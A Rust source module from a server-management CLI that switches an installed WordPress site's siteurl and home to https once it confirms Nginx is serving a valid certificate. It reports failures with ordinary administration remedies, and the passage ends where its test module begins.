//! `update --ssl` beyond issuing a certificate: recognises a site that
//! already serves HTTPS, and switches an installed WordPress (`siteurl`,
//! `home`) to `https://`.
//!
//! [`UrlSwitch::prepare`](crate::cli::https_urls::UrlSwitch::prepare) runs
//! before the update steps and
//! [`UrlSwitch::finish`](crate::cli::https_urls::UrlSwitch::finish) after the
//! final Nginx apply. WordPress must never advertise URLs the live Nginx does
//! not serve, so before any write (new certificate or not) HTTPS must be
//! *live*: e2sp's block is active in the site's config
//! ([`crate::nginx::https_block`]) and the running Nginx answers a local TLS
//! handshake with the installed, unexpired certificate
//! ([`crate::utils::tls_probe`]). Nothing here ever reverts working SSL.
//!
//! On a site that already has e2sp's active HTTPS block, the `--ssl` step
//! (which would only refuse) is replaced when there is a better answer:
//!
//! - a URL can still be switched: Nginx is reloaded and the switch finished
//!   (`UrlSwitch::Resume`);
//! - nothing is left to do and HTTPS is live: no-op, exit 0
//!   (`UrlSwitch::AlreadyEnabled`).
//!
//! Before the second is decided Nginx is reloaded, as an earlier run may have
//! ended before its reload; if that fails, so does the update
//! (`UrlSwitch::NotLoaded`).
//!
//! Otherwise the update fails (exit 1) with the actual cause: the step refuses
//! as HTTPS is not live (`UrlSwitch::NotLive`), or there is nothing to do for it,
//! but the URLs cannot be read (`UrlSwitch::UrlsUnknown`).
//!
//! Exit-code rule: `1` when a switch was needed and did not happen (HTTPS not
//! live, a write failed, WordPress still uses the old value). What e2sp
//! cannot look into (no WP-CLI, broken site) or leaves on purpose (constant,
//! other host, multisite) is a `⚠` with what to do and does not fail a new
//! `--ssl`, which never requires WP-CLI.

use std::net::SocketAddr;
use std::path::{Path, PathBuf};

use colored::Colorize;

use crate::cli::catch_up::NotCaughtUp;
use crate::cli::outcome::{ErrorCode, SiteState, WarningCode};
use crate::cli::setup::php_fallback_warning;
use crate::cli::setup::update::{manual_step_lines, update_ssl_outcome};
use crate::cli::update_steps::{
    NginxApply, Records, Reload, StepError, StepOutcome, UpdatePart, UpdateStep,
};
use crate::constants::{HTTPS_LIVE_TIMEOUT, WP_CLI_PATH};
use crate::nginx::config::NginxConfig;
use crate::nginx::https_block::HttpsBlock;
use crate::utils::acme_dir::{AcmeDir, KeyType};
use crate::utils::diag::{self, error_line};
use crate::utils::ssl::registrations;
use crate::utils::term::out;
use crate::utils::tls_probe::{HttpsProblem, check_https};
use crate::utils::wp_cli::{RunStep, WpCli, WpCliError, check_phar, ensure_wp_cli_state_dir};
use crate::utils::wp_guard::has_wp_config;
use crate::utils::wp_setup::{SslOutcome, is_installed};
use crate::utils::wp_urls::{
    KeepReason, KeptUrl, SiteUrls, UrlChange, UrlPlan, Verdict, display_url, plan_urls,
    read_site_urls, switch_steps, verdict,
};

/// What e2sp found out about a site's WordPress URLs.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(super) enum WpUrlState {
    /// No `wp-config.php`: a static site.
    NotWordPress,
    /// WordPress files without an installed WordPress (wizard not finished).
    NotInstalled,
    /// A multisite network: its URLs also live in network tables.
    Multisite,
    /// WP-CLI is unusable or the site does not load (cause).
    Unknown(String),
    /// Installed: what to switch and what stays.
    Installed(UrlPlan),
}

/// What `--ssl` means for this `update`, decided before its steps run.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(super) enum UrlSwitch {
    /// Nothing to do here: no `--ssl`, or `--setup` writes the URLs itself (it
    /// refuses an installed site).
    NotRequested,
    /// HTTPS is new: look at the site once the `--ssl` step is live.
    AfterSsl,
    /// HTTPS exists already and these changes are pending: replaces the
    /// `--ssl` step.
    Resume(UrlPlan),
    /// HTTPS is live and nothing can be switched: replaces the `--ssl` step
    /// with a no-op. `None` with `--setup`, which reports WordPress itself.
    AlreadyEnabled(Option<WpUrlState>),
    /// HTTPS does not work, or that cannot be checked: the `--ssl` step must
    /// refuse. The state of WordPress is reported separately (`None` with
    /// `--setup`).
    NotLive(HttpsProblem, Option<WpUrlState>),
    /// HTTPS is live, which replaces the `--ssl` step, but the WordPress URLs
    /// cannot be read (cause): a switch may be pending, so this is a failure of
    /// the switch, never "nothing to change".
    UrlsUnknown(String),
    /// Nginx cannot load the config with the HTTPS block (reported), so nobody
    /// can tell whether HTTPS works: replaces the `--ssl` step, which is skipped.
    /// The state of WordPress is reported separately (`None` with `--setup`).
    NotLoaded(NotCaughtUp, Option<WpUrlState>),
}

/// How the update ended, as far as the URL switch cares.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) struct UpdateRun {
    /// Outcome of the `--ssl` step.
    ssl: SslOutcome,
    /// `--wp` added WordPress in this run, maybe not completely, so it cannot be
    /// installed yet.
    wordpress_added: bool,
    /// Where the final apply left Nginx.
    apply: NginxApply,
}

impl UpdateRun {
    /// Collects the facts from the update's results (pure).
    ///
    /// # Arguments
    ///
    /// * `records` - Of the steps.
    /// * `apply` - Result of `cli::update::nginx::finish_update`.
    pub(super) fn collect(records: &Records, apply: NginxApply) -> Self {
        Self {
            ssl: update_ssl_outcome(records),
            wordpress_added: records
                .wordpress()
                .is_some_and(StepOutcome::may_have_added_wordpress),
            apply,
        }
    }
}

/// The outcome of a switch that failed although HTTPS is live: WordPress does
/// not (provably) use a new URL.
///
/// # Arguments
///
/// * `state` - Whether anything was written.
fn switch_failed(state: SiteState) -> StepOutcome {
    StepOutcome::Failed(StepError::undone(ErrorCode::WordpressUrlsFailed, state))
}

/// How a switch ends for which the state of WordPress alone decides (pure);
/// `None` if there is no WordPress.
fn outcome_of_state(state: &WpUrlState) -> Option<StepOutcome> {
    match state {
        WpUrlState::NotWordPress => None,
        // Nothing that e2sp can or needs to switch.
        WpUrlState::NotInstalled | WpUrlState::Multisite | WpUrlState::Installed(_) => {
            Some(StepOutcome::Unchanged)
        }
        WpUrlState::Unknown(_) => Some(StepOutcome::Skipped),
    }
}

/// What to do after the update steps.
#[derive(Debug, Clone, PartialEq, Eq)]
enum UrlAction {
    /// Nothing to do or say.
    Nothing,
    /// Inspect the site, then switch what can be switched.
    InspectAndSwitch,
    /// Carry out a plan made before the steps.
    Switch(UrlPlan),
    /// Only report this state.
    Report(WpUrlState),
    /// HTTPS is not (provably) live: say how to finish later.
    Postpone,
    /// The URLs cannot be read (cause), so nobody can say that all is done.
    Fail(String),
}

impl UrlSwitch {
    /// Decides what `--ssl` does before any update step runs, announcing a
    /// replaced `--ssl` step.
    ///
    /// Only a site with e2sp's active HTTPS block is inspected here (reads,
    /// a reload of Nginx and a local TLS handshake, no change); otherwise the
    /// `--ssl` step decides.
    ///
    /// # Arguments
    ///
    /// * `ssl` - `--ssl` was passed.
    /// * `setup` - `--setup` was passed.
    /// * `current_config` - The site's nginx config text.
    /// * `nginx_config` - The site (built with SSL; resolved PHP version).
    /// * `load` - Has Nginx load the config as it is; gets the text for a
    ///   failure ([`crate::cli::catch_up::catch_up`]).
    pub(super) fn prepare(
        ssl: bool,
        setup: bool,
        current_config: &str,
        nginx_config: &NginxConfig,
        load: impl FnOnce(&str) -> Result<(), NotCaughtUp>,
    ) -> Self {
        if !ssl {
            return Self::NotRequested;
        }
        let HttpsBlock::Active(listens) = nginx_config.https_block_in(current_config) else {
            return if setup {
                Self::NotRequested
            } else {
                Self::AfterSsl
            };
        };
        let state = (!setup).then(|| inspect_site(nginx_config));
        let site_name = &nginx_config.site_name;
        let load = || {
            load(&format!(
                "Site '{site_name}' has an HTTPS block, but Nginx could not be reloaded and may not use it."
            ))
        };
        let check = || check_site_https(&listens, nginx_config);
        let switch = Self::for_https_site(state, load, check);
        if let Some(line) = switch.announcement(site_name) {
            out!("{line}");
        }
        switch
    }

    /// Picks the variant for a site with an active HTTPS block.
    ///
    /// # Arguments
    ///
    /// * `state` - From [`inspect_site`]; `None` with `--setup`.
    /// * `load` - Has Nginx load the config; `check` asks what it then serves.
    /// * `check` - Whether HTTPS is live; asked only when it decides (a
    ///   resumed switch reloads and checks after the steps).
    fn for_https_site(
        state: Option<WpUrlState>,
        load: impl FnOnce() -> Result<(), NotCaughtUp>,
        check: impl FnOnce() -> Result<(), HttpsProblem>,
    ) -> Self {
        match state {
            Some(WpUrlState::Installed(plan)) if !plan.changes.is_empty() => Self::Resume(plan),
            state => match load() {
                Ok(()) => Self::for_loaded_site(state, check()),
                Err(failed) => Self::NotLoaded(failed, state),
            },
        }
    }

    /// [`UrlSwitch::for_https_site`] without a pending change, once Nginx has
    /// loaded the config (pure).
    ///
    /// # Arguments
    ///
    /// * `state` - See there.
    /// * `live` - Whether HTTPS is live.
    fn for_loaded_site(state: Option<WpUrlState>, live: Result<(), HttpsProblem>) -> Self {
        match (live, state) {
            (Err(problem), state) => Self::NotLive(problem, state),
            (Ok(()), Some(WpUrlState::Unknown(cause))) => Self::UrlsUnknown(cause),
            (Ok(()), state) => Self::AlreadyEnabled(state),
        }
    }

    /// The line announcing that the `--ssl` step is replaced (pure).
    fn announcement(&self, site_name: &str) -> Option<String> {
        let what = match self {
            Self::Resume(_) => "finishing the switch of WordPress to https",
            Self::AlreadyEnabled(_) => "nothing to change",
            _ => return None,
        };
        Some(format!(
            "✓ SSL is already enabled for site '{site_name}'; {what}"
        ))
    }

    /// Whether the `--ssl` step must not run: this replaces it.
    pub(super) fn replaces_ssl_step(&self) -> bool {
        matches!(
            self,
            Self::Resume(_) | Self::AlreadyEnabled(_) | Self::UrlsUnknown(_) | Self::NotLoaded(..)
        )
    }

    /// Whether e2sp's HTTPS block was there before the update, and Nginx was told
    /// to load it if the final apply succeeds ([`UrlSwitch::Resume`] reloads only then).
    pub(super) fn had_https(&self) -> bool {
        self.replaces_ssl_step() && !matches!(self, Self::NotLoaded(..))
    }

    /// Records what became of a replaced `--ssl` step: nothing to do, or
    /// skipped because Nginx did not load the config, which is a record too.
    pub(super) fn record_replaced_step(&self, records: &mut Records) {
        let ssl = UpdatePart::Step(UpdateStep::Ssl);
        match self {
            Self::Resume(_) | Self::AlreadyEnabled(_) | Self::UrlsUnknown(_) => {
                records.push(ssl, StepOutcome::Unchanged, vec![]);
            }
            Self::NotLoaded(failed, _) => {
                let error = StepOutcome::Failed(StepError::partial(failed.code));
                records.push(UpdatePart::NginxReload, error, vec![failed.text.clone()]);
                records.push(ssl, StepOutcome::Skipped, vec![]);
            }
            Self::NotRequested | Self::AfterSsl | Self::NotLive(..) => {}
        }
    }

    /// Lets the `--ssl` step run, or refuses it with the actual cause.
    ///
    /// # Arguments
    ///
    /// * `nginx_config` - The site being updated.
    ///
    /// # Errors
    ///
    /// `https_not_working` (already reported) for [`UrlSwitch::NotLive`]; nothing
    /// was changed.
    pub(super) fn allow_ssl_step(&self, nginx_config: &NginxConfig) -> Result<(), StepError> {
        let Self::NotLive(problem, _) = self else {
            return Ok(());
        };
        error_lines(&refusal_lines(problem, nginx_config, registrations));
        Err(StepError::https_not_working())
    }

    /// Whether Nginx must be reloaded even if no step changes its config: an
    /// earlier reload may have failed, leaving the HTTPS block on disk only. Not
    /// again if [`UrlSwitch::prepare`] did it or failed to.
    pub(super) fn reload(&self) -> Reload {
        match self {
            Self::Resume(_) => Reload::Always,
            Self::AlreadyEnabled(_)
            | Self::NotLive(..)
            | Self::UrlsUnknown(_)
            | Self::NotLoaded(..) => Reload::Done,
            Self::NotRequested | Self::AfterSsl => Reload::Quietly,
        }
    }

    /// The outcome when [`UrlSwitch::action`] has nothing to do or say (pure):
    /// a refused or skipped `--ssl` still knows what it found, although its own text says
    /// enough.
    fn unsaid_outcome(&self) -> Option<StepOutcome> {
        match self {
            Self::NotLive(_, Some(state)) | Self::NotLoaded(_, Some(state)) => {
                outcome_of_state(state)
            }
            _ => None,
        }
    }

    /// Picks what to do once the update steps ran (pure).
    fn action(self, run: UpdateRun) -> UrlAction {
        match self {
            Self::NotRequested => UrlAction::Nothing,
            // "Finish the installation at https://…" would be wrong now.
            Self::NotLive(_, Some(WpUrlState::NotInstalled))
            | Self::NotLoaded(_, Some(WpUrlState::NotInstalled)) => UrlAction::Nothing,
            Self::NotLive(_, Some(state))
            | Self::NotLoaded(_, Some(state))
            | Self::AlreadyEnabled(Some(state)) => UrlAction::Report(state),
            Self::NotLive(_, None) | Self::NotLoaded(_, None) | Self::AlreadyEnabled(None) => {
                UrlAction::Nothing
            }
            Self::UrlsUnknown(cause) => UrlAction::Fail(cause),
            Self::Resume(plan) if run.apply == NginxApply::Reloaded => UrlAction::Switch(plan),
            Self::Resume(_) => UrlAction::Postpone,
            Self::AfterSsl if run.ssl != SslOutcome::Succeeded || run.wordpress_added => {
                UrlAction::Nothing
            }
            Self::AfterSsl => match run.apply {
                NginxApply::Reloaded => UrlAction::InspectAndSwitch,
                NginxApply::ReloadFailed => UrlAction::Postpone,
                // The HTTPS block was taken back: `http://` stays right.
                _ => UrlAction::Nothing,
            },
        }
    }

    /// Switches the URLs after the update steps, or reports why not.
    ///
    /// # Arguments
    ///
    /// * `nginx_config` - The updated site.
    /// * `run` - How the steps ended.
    ///
    /// # Returns
    ///
    /// How it ended (reported): `Unchanged` if no URL can or needs to be
    /// switched, `Skipped` if the Nginx changes are not live, or if WordPress
    /// could not be asked although this run enabled HTTPS or HTTPS does not work.
    /// `None` if there is nothing to tell: no `--ssl`, no
    /// WordPress that was there before, or no HTTPS.
    pub(super) fn finish(self, nginx_config: &NginxConfig, run: UpdateRun) -> Option<StepOutcome> {
        let unsaid = self.unsaid_outcome();
        let state = match self.action(run) {
            UrlAction::Nothing => return unsaid,
            UrlAction::Postpone => return postpone(nginx_config),
            UrlAction::Fail(cause) => {
                error_lines(&unreadable_lines(&cause, nginx_config));
                return Some(switch_failed(SiteState::Unchanged));
            }
            UrlAction::Report(state) => state,
            UrlAction::Switch(plan) => WpUrlState::Installed(plan),
            UrlAction::InspectAndSwitch => inspect_site(nginx_config),
        };
        match state {
            WpUrlState::Installed(plan) => {
                Some(switch_urls(&runner_for(nginx_config), &plan, nginx_config))
            }
            other => {
                report_state(&other, nginx_config);
                outcome_of_state(&other)
            }
        }
    }
}

/// Leaves the URLs to a later run, because the Nginx changes are not live. A
/// static site has none.
fn postpone(nginx_config: &NginxConfig) -> Option<StepOutcome> {
    if !has_wp_config(Path::new(&nginx_config.root)) {
        return None;
    }
    error_lines(&postponed_lines(&nginx_config.site_name));
    Some(StepOutcome::Skipped)
}

/// Checks that the running Nginx serves the site over HTTPS (see
/// [`check_https`]), giving a reload [`HTTPS_LIVE_TIMEOUT`] to take effect.
///
/// # Arguments
///
/// * `listens` - Addresses of its active HTTPS block.
/// * `nginx_config` - The site.
///
/// # Errors
///
/// Why HTTPS is not live.
fn check_site_https(
    listens: &[SocketAddr],
    nginx_config: &NginxConfig,
) -> Result<(), HttpsProblem> {
    check_https(
        listens,
        &nginx_config.site_name,
        &fullchain_of(nginx_config),
        HTTPS_LIVE_TIMEOUT,
    )
}

/// [`check_site_https`] with the addresses that the config on the disk has now.
///
/// # Errors
///
/// Why HTTPS is not live; without e2sp's active block: not served.
pub(super) fn check_https_now(nginx_config: &NginxConfig) -> Result<(), HttpsProblem> {
    let config = std::fs::read_to_string(&nginx_config.nginx_config_file_path).unwrap_or_default();
    match nginx_config.https_block_in(&config) {
        HttpsBlock::Active(listens) => check_site_https(&listens, nginx_config),
        _ => Err(HttpsProblem::NotServed),
    }
}

/// The site's installed certificate chain.
fn fullchain_of(nginx_config: &NginxConfig) -> PathBuf {
    Path::new(&nginx_config.ssl_dir()).join("fullchain.pem")
}

/// WP-CLI runner of the site, with the PHP CLI of its PHP-FPM version.
fn runner_for(nginx_config: &NginxConfig) -> WpCli {
    WpCli::for_site(Path::new(&nginx_config.root), nginx_config.php_version)
}

/// Finds out what the site's WordPress URLs need; changes nothing but the
/// shared WP-CLI state dir.
///
/// # Arguments
///
/// * `nginx_config` - The site.
fn inspect_site(nginx_config: &NginxConfig) -> WpUrlState {
    if !has_wp_config(Path::new(&nginx_config.root)) {
        return WpUrlState::NotWordPress;
    }
    if let Err(e) = check_phar(Path::new(WP_CLI_PATH)).and_then(|()| ensure_wp_cli_state_dir()) {
        return unknown(&e);
    }
    let cli = runner_for(nginx_config);
    if let Some(warning) = php_fallback_warning(cli.php_choice(), nginx_config.php_version) {
        warn(WarningCode::PhpCliFallback, &warning);
    }
    inspect_wordpress(&cli, &nginx_config.site_name)
}

/// [`inspect_site`] for a site with a `wp-config.php` and a usable WP-CLI.
///
/// # Arguments
///
/// * `runner` - The site's WP-CLI runner.
/// * `site_name` - Validated site name.
fn inspect_wordpress(runner: &impl RunStep, site_name: &str) -> WpUrlState {
    match is_installed(runner) {
        Ok(true) => {}
        Ok(false) => return WpUrlState::NotInstalled,
        Err(e) => return unknown(&e),
    }
    match read_site_urls(runner) {
        Ok(urls) if urls.multisite => WpUrlState::Multisite,
        Ok(urls) => WpUrlState::Installed(plan_urls(&urls, site_name)),
        Err(e) => unknown(&e),
    }
}

/// [`WpUrlState::Unknown`] (pure); the error's text is safe to print.
fn unknown(error: &WpCliError) -> WpUrlState {
    WpUrlState::Unknown(error.to_string())
}

/// Carries out `plan`: reports the URLs left alone, checks HTTPS is live, then
/// [`write_urls`].
///
/// # Arguments
///
/// * `cli` - The site's runner.
/// * `plan` - From [`plan_urls`].
/// * `nginx_config` - The site.
///
/// # Returns
///
/// `Failed` (already reported) if any URL of `plan.changes` was not switched:
/// `https_not_working`, before anything is written, or `wordpress_urls_failed`.
fn switch_urls(cli: &WpCli, plan: &UrlPlan, nginx_config: &NginxConfig) -> StepOutcome {
    for kept in &plan.kept {
        warn(WarningCode::WordpressUrlKept, &kept_line(kept));
    }
    if plan.changes.is_empty() {
        if plan.kept.is_empty() {
            out!("✓ WordPress already uses https:// URLs");
        }
        return StepOutcome::Unchanged;
    }
    if let Err(problem) = check_https_now(nginx_config) {
        let headline = "✗ WordPress was not switched to https";
        error_lines(&not_live_lines(
            headline,
            &problem,
            nginx_config,
            registrations,
        ));
        return StepOutcome::Failed(StepError::unchanged(ErrorCode::HttpsNotWorking));
    }
    out!("Switching WordPress to https with WP-CLI...");
    write_urls(cli, cli, plan, &nginx_config.site_name)
}

/// Writes the pending changes and reports each by what WordPress then uses.
///
/// # Arguments
///
/// * `runner` - Runs the commands.
/// * `cli` - The site's runner, for the exact manual commands.
/// * `plan` - With at least one change.
/// * `site_name` - The site.
///
/// # Returns
///
/// `Failed` (already reported) if any URL was not switched.
fn write_urls(runner: &impl RunStep, cli: &WpCli, plan: &UrlPlan, site_name: &str) -> StepOutcome {
    let (written, after) = write_and_read_back(runner, &plan.changes);
    let report = switch_report(cli, &plan.changes, &written, &after, site_name);
    report.switched.iter().for_each(|line| out!("{line}"));
    error_lines(&report.failed);
    if report.failed.is_empty() {
        StepOutcome::Changed
    } else {
        switch_failed(state_after_writes(plan, &written, &after))
    }
}

/// What a switch that failed for at least one URL has changed (pure).
///
/// # Arguments
///
/// * `plan` - What was to be written, and both rows before that.
/// * `written`, `after` - From [`write_and_read_back`].
///
/// # Returns
///
/// `Unchanged` only if it is certain: every write failed, and both rows are
/// what they were. Code of the site can store another value than the one it
/// was given, or change the other option too, and still make the command fail.
fn state_after_writes(
    plan: &UrlPlan,
    written: &[Written],
    after: &Result<SiteUrls, WpCliError>,
) -> SiteState {
    let rows_kept = after.as_ref().is_ok_and(|urls| urls.rows() == plan.rows);
    if rows_kept && written.iter().all(Result::is_err) {
        SiteState::Unchanged
    } else {
        SiteState::Partial
    }
}

/// Result of writing one option, as WP-CLI tells it.
type Written = Result<(), WpCliError>;

/// Writes every change, each whatever became of the others, then reads the
/// URLs back.
///
/// # Arguments
///
/// * `runner` - The site's runner.
/// * `changes` - What to write.
///
/// # Returns
///
/// One [`Written`] per change, in order, and the read-back.
fn write_and_read_back(
    runner: &impl RunStep,
    changes: &[UrlChange],
) -> (Vec<Written>, Result<SiteUrls, WpCliError>) {
    let written = switch_steps(changes)
        .iter()
        .map(|step| runner.run(&step.cli).map(|_| ()))
        .collect();
    (written, read_site_urls(runner))
}

/// Lines reporting a switch.
#[derive(Debug, Default, PartialEq, Eq)]
struct SwitchReport {
    /// One line per switched option.
    switched: Vec<String>,
    /// Everything about the others; empty if all were switched.
    failed: Vec<String>,
}

/// Reports each change by its [`Verdict`] (pure).
///
/// A command to paste is printed only for an option whose write failed and
/// whose row still lacks the new value: for an overridden one, or one the
/// site's code altered, the same command would change nothing.
///
/// # Arguments
///
/// * `cli` - The site's runner (exact manual commands).
/// * `changes` - What was to be written.
/// * `written` - From [`write_and_read_back`], same order.
/// * `after` - Its read-back.
/// * `site_name` - The site.
fn switch_report(
    cli: &WpCli,
    changes: &[UrlChange],
    written: &[Written],
    after: &Result<SiteUrls, WpCliError>,
    site_name: &str,
) -> SwitchReport {
    let mut report = SwitchReport::default();
    let mut retry = Vec::new();
    for (change, written) in changes.iter().zip(written) {
        let verdict = after.as_ref().ok().map(|urls| verdict(change, urls));
        let name = change.option.name();
        match (verdict, written) {
            (Some(Verdict::Switched), _) => report.switched.push(switched_line(change)),
            (Some(Verdict::Overridden), _) => report.failed.push(not_used_line(
                change,
                after,
                "although the option holds the https URL: a plugin or custom code overrides it",
            )),
            (Some(Verdict::NotStored), Ok(())) => report.failed.push(not_used_line(
                change,
                after,
                "although WP-CLI reported success: a plugin or custom code changed the write",
            )),
            (None, Ok(())) => report
                .failed
                .push(format!("✗ WordPress {name} was written but not checked")),
            (Some(Verdict::NotStored) | None, Err(e)) => {
                report
                    .failed
                    .push(format!("✗ WordPress {name} was not switched to https: {e}"));
                retry.push(change.clone());
            }
        }
    }
    if let Err(e) = after {
        report
            .failed
            .push(format!("✗ The WordPress URLs could not be read back: {e}"));
    }
    if !report.failed.is_empty() {
        report.failed.extend(closing_lines(cli, &retry, site_name));
    }
    report
}

/// What to do after a failed switch (pure): the re-run, and the exact
/// commands for the writes worth retrying.
///
/// # Arguments
///
/// * `cli` - The site's runner.
/// * `retry` - Changes whose write failed.
/// * `site_name` - The site.
fn closing_lines(cli: &WpCli, retry: &[UrlChange], site_name: &str) -> Vec<String> {
    let by_hand = if retry.is_empty() {
        ""
    } else {
        "  (or by hand:)"
    };
    let mut lines = vec![
        SSL_KEPT.to_string(),
        format!(
            "  Fix the cause, then run: {}{by_hand}",
            rerun_command(site_name)
        ),
    ];
    lines.extend(
        switch_steps(retry)
            .iter()
            .flat_map(|step| manual_step_lines(cli, step)),
    );
    lines
}

/// The registrations of a domain, or why acme.sh could not be asked: see
/// [`registrations`].
type Registrations = Result<Vec<AcmeDir>, String>;

/// Lines refusing the `--ssl` step.
///
/// # Arguments
///
/// * `problem` - Why HTTPS is not live.
/// * `nginx_config` - The site.
/// * `registrations` - See [`not_live_lines`].
fn refusal_lines(
    problem: &HttpsProblem,
    nginx_config: &NginxConfig,
    registrations: impl FnOnce(&str) -> Registrations,
) -> Vec<String> {
    let headline = format!(
        "✗ SSL is set up for site '{}', but HTTPS is not live",
        nginx_config.site_name
    );
    not_live_lines(&headline, problem, nginx_config, registrations)
}

/// [`unknown_lines`] as an error (pure).
///
/// # Arguments
///
/// See [`unknown_lines`].
fn unreadable_lines(cause: &str, nginx_config: &NginxConfig) -> Vec<String> {
    let mut lines = unknown_lines(cause, nginx_config);
    lines[0].insert_str(0, "✗ ");
    lines
}

/// Lines when HTTPS is not live: the cause and how to finish.
///
/// # Arguments
///
/// * `headline` - What did not happen; the cause is appended.
/// * `problem` - From [`check_site_https`].
/// * `nginx_config` - The site.
/// * `registrations` - Looks up those of the site; called only if its certificate
///   has expired.
fn not_live_lines(
    headline: &str,
    problem: &HttpsProblem,
    nginx_config: &NginxConfig,
    registrations: impl FnOnce(&str) -> Registrations,
) -> Vec<String> {
    let site_name = &nginx_config.site_name;
    let fullchain = fullchain_of(nginx_config);
    let fullchain = fullchain.display();
    let rerun = rerun_command(site_name);
    let (cause, remedy) = match problem {
        HttpsProblem::CertificateUnreadable => (
            format!("the certificate {fullchain} is missing or unreadable."),
            vec![format!("  Restore that file, then run: {rerun}")],
        ),
        HttpsProblem::CertificateExpired => (
            format!("the certificate {fullchain} has expired."),
            renewal_lines(site_name, &registrations(site_name))
                .into_iter()
                .chain([format!("  Then run: {rerun}")])
                .collect(),
        ),
        HttpsProblem::ExpiryUnknown(error) => (
            format!("openssl could not tell whether the certificate {fullchain} has expired: {error}"),
            vec![format!("  Fix openssl, then run: {rerun}")],
        ),
        HttpsProblem::ProbeFailed(error) => (
            format!("it could not be checked, because openssl did not run: {error}"),
            vec![format!("  Fix or install openssl, then run: {rerun}")],
        ),
        HttpsProblem::NotServed => (
            format!(
                "Nginx does not answer https://{site_name} on this server with the installed certificate."
            ),
            vec![
                "  Check that port 443 is not used by another program, that no site sets `proxy_protocol` on it (it then applies to all of them), and see /var/log/nginx/error.log.".to_string(),
                format!("  Then run: sudo nginx -t && sudo systemctl reload nginx && {rerun}"),
            ],
        ),
    };
    std::iter::once(format!("{headline}: {cause}"))
        .chain(remedy)
        .collect()
}

/// How to replace an expired certificate (pure): one command for each registration,
/// with `--ecc` where acme.sh needs it, or it may look into the wrong directory and
/// do nothing.
///
/// `--force`: acme.sh may hold a newer certificate it failed to install, and would
/// then skip the renewal as not due.
///
/// # Arguments
///
/// * `site_name` - The site.
/// * `registrations` - What acme.sh renews for it.
fn renewal_lines(site_name: &str, registrations: &Registrations) -> Vec<String> {
    let command = |key: KeyType| key.renewal_command("acme.sh", site_name);
    match registrations {
        Ok(dirs) if dirs.is_empty() => vec![format!(
            "  acme.sh does not renew a certificate for '{site_name}': replace that file by a valid certificate, and privkey.pem next to it by its key."
        )],
        Ok(dirs) => dirs
            .iter()
            .map(|dir| format!("  Renew it as root: {}", command(dir.key_type)))
            .collect(),
        Err(cause) => vec![
            format!("  acme.sh could not be asked which kind of key it has: {cause}"),
            format!(
                "  Once acme.sh works, renew it as root: {} (ECC key) or {} (RSA key)",
                command(KeyType::Ecc),
                command(KeyType::Rsa)
            ),
        ],
    }
}

/// Reassurance closing every failed switch.
const SSL_KEPT: &str = "  SSL stays enabled.";

/// The command that finishes an incomplete switch (see
/// [`UrlSwitch::Resume`]).
fn rerun_command(site_name: &str) -> String {
    format!("sudo e2sp update {site_name} --ssl")
}

/// Line for an option WordPress still uses with another value (pure).
///
/// # Arguments
///
/// * `change` - What was to be written.
/// * `after` - The read-back.
/// * `why` - Completes the sentence.
fn not_used_line(change: &UrlChange, after: &Result<SiteUrls, WpCliError>, why: &str) -> String {
    let now = after
        .as_ref()
        .map(|urls| display_url(&urls.get(change.option).value))
        .unwrap_or_default();
    format!(
        "✗ WordPress still uses {} = {now} {why}",
        change.option.name()
    )
}

/// Line for a verified change (pure).
fn switched_line(change: &UrlChange) -> String {
    format!(
        "✓ WordPress {}: {} -> {}",
        change.option.name(),
        change.from,
        change.to
    )
}

/// Warning text for a URL left alone (pure). When a constant sets it, says so
/// (changing the option would do nothing) and, if known, what to set.
fn kept_line(kept: &KeptUrl) -> String {
    let (name, constant) = (kept.option.name(), kept.option.constant());
    let line = format!(
        "WordPress {name} left unchanged ({}): {}",
        display_url(&kept.value),
        kept.reason
    );
    match &kept.reason {
        KeepReason::Constant { target } => format!(
            "{line}. To use https, set it where it is defined (usually wp-config.php): define( '{constant}', '{}' );",
            target.replace('\'', "\\'")
        ),
        _ if kept.fixed_by_constant => format!(
            "{line}. The {constant} constant (usually in wp-config.php) sets it, maybe to another value for web requests: check there that it uses https"
        ),
        _ => line,
    }
}

/// Lines when HTTPS could not be made live, so the URLs stay `http://`
/// (pure).
fn postponed_lines(site_name: &str) -> Vec<String> {
    vec![
        "  WordPress URLs were not switched to https: the Nginx changes are not live.".to_string(),
        format!(
            "  If WordPress is installed, run this once Nginx is reloaded: {}",
            rerun_command(site_name)
        ),
    ]
}

/// Warning for a WordPress whose URLs could not be read (pure).
///
/// # Arguments
///
/// * `cause` - Why, safe to print.
/// * `nginx_config` - The site (name, and PHP version for the package names).
fn unknown_lines(cause: &str, nginx_config: &NginxConfig) -> Vec<String> {
    let php = nginx_config.php_version;
    vec![
        format!("WordPress URLs not checked: {cause}"),
        "  If WordPress is installed, siteurl and home may still use http://.".to_string(),
        format!(
            "  Fix the cause (WP-CLI at {WP_CLI_PATH}, php{php}-cli, php{php}-mysql or the site itself), then run: {}",
            rerun_command(&nginx_config.site_name)
        ),
        "  Without WP-CLI: change both URLs in wp-admin > Settings > General.".to_string(),
    ]
}

/// Reports a state in which nothing can be switched. A static site is
/// silent; [`WpUrlState::Installed`] is handled by [`switch_urls`].
///
/// # Arguments
///
/// * `state` - From [`inspect_site`].
/// * `nginx_config` - The site.
fn report_state(state: &WpUrlState, nginx_config: &NginxConfig) {
    let site_name = &nginx_config.site_name;
    match state {
        WpUrlState::NotWordPress | WpUrlState::Installed(_) => {}
        WpUrlState::NotInstalled => out!(
            "  WordPress is not installed yet; finish it at https://{site_name} so it uses https"
        ),
        WpUrlState::Multisite => warn(
            WarningCode::WordpressMultisite,
            "WordPress multisite: its URLs were left unchanged; switch the network's sites to https by hand",
        ),
        WpUrlState::Unknown(cause) => {
            let text = unknown_lines(cause, nginx_config).join("\n");
            warn(WarningCode::WordpressUrlsUnknown, &text);
        }
    }
}

/// Prints `message` to stderr after a yellow `⚠`, and records it as the warning
/// `code`.
fn warn(code: WarningCode, message: &str) {
    diag::warn(code, None, &format!("{} {message}", "⚠".yellow()));
}

/// Reports `lines` as the error of the current step.
fn error_lines(lines: &[String]) {
    lines.iter().for_each(|line| error_line(line));
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::cli::update_steps::{FAILED, PRESENT, ver, wp_step};
    use crate::constants::NGINX_HTTPS_CONFIG_MARKER;
    use crate::nginx::config::NginxProtocol;
    use crate::utils::wp_cli::{PhpCliChoice, WpCliStep};
    use crate::utils::wp_urls::{ReportedUrl, UrlOption};
    use std::cell::RefCell;
    use tempfile::TempDir;

